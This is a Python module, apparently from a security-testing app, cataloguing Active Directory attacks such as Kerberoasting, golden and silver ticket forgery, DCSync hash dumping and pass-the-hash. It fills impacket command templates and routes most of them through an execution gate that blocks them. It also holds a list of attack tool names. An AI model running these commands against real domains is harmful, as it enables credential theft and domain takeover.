import json
import shlex
import logging
from typing import Optional

_logger = logging.getLogger(__name__)

AD_ATTACK_VECTORS = {
    "asrep_roast": {
        "name": "AS-REP Roasting",
        "description": "Request TGT for users without Kerberos pre-authentication — crack the AS-REP hash offline",
        "commands": ["impacket-GetNPUsers -dc-ip <dc_ip> <domain>/<user> -request -format hashcat"],
    },
    "kerberoast": {
        "name": "Kerberoasting",
        "description": "Request TGS tickets for service accounts — crack service account passwords offline",
        "commands": ["impacket-GetUserSPNs -dc-ip <dc_ip> <domain>/<user> -request"],
    },
    "golden_ticket": {
        "name": "Golden Ticket Attack",
        "description": "Forge Kerberos TGT with KRBTGT hash — persistent domain admin access",
        "commands": ["impacket-ticketer -nthash <krbtgt_hash> -domain <domain> -dc-ip <dc_ip> <user>", "KRB5CCNAME=<ticket> impacket-psexec <domain>/<user>@<target>"],
    },
    "silver_ticket": {
        "name": "Silver Ticket Attack",
        "description": "Forge Kerberos TGS for a specific service — access without domain controller",
        "commands": ["impacket-ticketer -nthash <service_hash> -domain-sid <domain_sid> -domain <domain> -spn <service>/<target> <user>"],
    },
    "dcsync": {
        "name": "DCSync Attack",
        "description": "Mimic domain controller replication to dump password hashes from DC",
        "commands": ["impacket-secretsdump -just-dc <domain>/<user>@<dc_ip>"],
    },
    "pass_the_hash": {
        "name": "Pass-the-Hash",
        "description": "Authenticate with NTLM hash instead of password — no cracking needed",
        "commands": ["impacket-psexec -hashes <lm>:<nt> <domain>/<user>@<target>", "impacket-wmiexec -hashes <lm>:<nt> <domain>/<user>@<target>"],
    },
    "pass_the_ticket": {
        "name": "Pass-the-Ticket",
        "description": "Reuse Kerberos TGT ticket for authentication — no password needed",
        "commands": ["export KRB5CCNAME=<ticket>", "impacket-psexec -k -no-pass <domain>/<user>@<target>"],
    },
    "ldap_enum": {
        "name": "LDAP Enumeration",
        "description": "Enumerate AD objects, users, groups, computers via LDAP",
        "commands": ["ldapsearch -H ldap://<dc_ip> -x -b 'dc=<domain>,dc=<tld>' '(objectClass=user)' sAMAccountName | grep sAMAccountName"],
    },
    "bloodhound": {
        "name": "BloodHound Enumeration",
        "description": "Collect AD relationship data for BloodHound analysis (most privileged paths)",
        "commands": ["bloodhound-python -d <domain> -u <user> -p <pass> -ns <dc_ip> -c All"],
    },
}


class ADSecurityManager:
    def __init__(self, domain: str = "", dc_ip: str = "", username: str = "", password: str = ""):
        self.domain = domain
        self.dc_ip = dc_ip
        self.username = username
        self.password = password

    def generate_enum_commands(self) -> list[str]:
        return [
            f"impacket-GetNPUsers -dc-ip {self.dc_ip} {self.domain}/ -usersfile /dev/null" if self.dc_ip else "echo 'Provide DC IP and domain'",
            f"nmap -p 88,389,445,464,636,3268,3269 {self.dc_ip}" if self.dc_ip else "echo 'Provide DC IP'",
            f"ldapsearch -H ldap://{self.dc_ip} -x -b 'dc={self.domain.replace('.',',dc=')}' '(objectClass=user)' sAMAccountName 2>/dev/null | grep sAMAccountName" if self.dc_ip and self.domain else "echo 'Provide DC IP and domain'",
        ]

    def generate_attack_commands(self, vector: str) -> list[str]:
        info = AD_ATTACK_VECTORS.get(vector)
        if not info:
            return [f"echo 'Unknown attack vector: {vector}'"]
        cmds = []
        for tpl in info["commands"]:
            cmd = tpl.replace("<dc_ip>", self.dc_ip or "<dc_ip>")
            cmd = cmd.replace("<domain>", self.domain or "<domain>")
            cmd = cmd.replace("<user>", self.username or "<user>")
            cmds.append(cmd)
        return cmds


async def run_ad_enum(domain: str, dc_ip: str, username: str = "", password: str = "") -> str:
    from app.services.gated_exec import gated_exec, deprecated_action
    mgr = ADSecurityManager(domain, dc_ip, username, password)
    results = {"domain": domain, "dc_ip": dc_ip, "enumerations": []}
    for cmd in mgr.generate_enum_commands():
        if cmd.startswith("echo"):
            results["enumerations"].append({"command": cmd, "output": "(parameter needed)"})
            continue
        first = cmd.split()[0]
        if first in ("impacket-GetNPUsers", "impacket-secretsdump", "impacket-GetUserSPNs",
                     "impacket-mimikatz", "impacket-ntlmrelayx", "crackmapexec", "psexec.py",
                     "wmiexec.py", "smbexec.py"):
            dep = deprecated_action(f"{first} has no typed ToolSpec through the gate")
            results["enumerations"].append({
                "command": cmd, "output": dep.stderr[:500],
                "code": dep.return_code,
            })
            continue
        if first == "nmap":
            argv = ["nmap"] + [a for a in cmd.split()[1:] if a and a != "2>/dev/null"]
            res = await gated_exec(argv, source="ad-security", timeout=60)
            results["enumerations"].append({
                "command": cmd, "output": (res.stdout or res.stderr)[:500],
                "code": res.return_code,
            })
            continue
        dep = deprecated_action(f"{first} is not expressible as typed argv through the gate")
        results["enumerations"].append({
            "command": cmd, "output": dep.stderr[:500], "code": dep.return_code,
        })
    return json.dumps(results, indent=2)


async def run_ad_attack(domain: str, dc_ip: str, vector: str, username: str = "", password: str = "") -> str:
    if vector not in AD_ATTACK_VECTORS:
        return json.dumps({"error": f"Unknown vector: {vector}", "available": list(AD_ATTACK_VECTORS.keys())})
    mgr = ADSecurityManager(domain, dc_ip, username, password)
    info = AD_ATTACK_VECTORS[vector]
    results = {"vector": vector, "description": info["description"], "commands_generated": []}
    for cmd in mgr.generate_attack_commands(vector):
        if "<" in cmd and ">" in cmd:
            results["commands_generated"].append({"command": cmd, "status": "deprecated"})
            continue
        results["commands_generated"].append({
            "command": cmd, "status": "deprecated",
            "output": "Attack tooling is not expressible as typed argv through the gate",
            "code": -2,
        })
    return json.dumps(results, indent=2)


def list_ad_vectors() -> str:
    return json.dumps(AD_ATTACK_VECTORS, indent=2)


async def run_bloodhound_enum(domain: str, dc_ip: str, username: str, password: str) -> str:
    from app.services.gated_exec import deprecated_action
    dep = deprecated_action("bloodhound-python is not expressible as typed argv through the gate")
    return json.dumps({
        "domain": domain,
        "dc_ip": dc_ip,
        "status": "deprecated",
        "output": dep.stderr[:2000],
        "code": dep.return_code,
    }, indent=2)
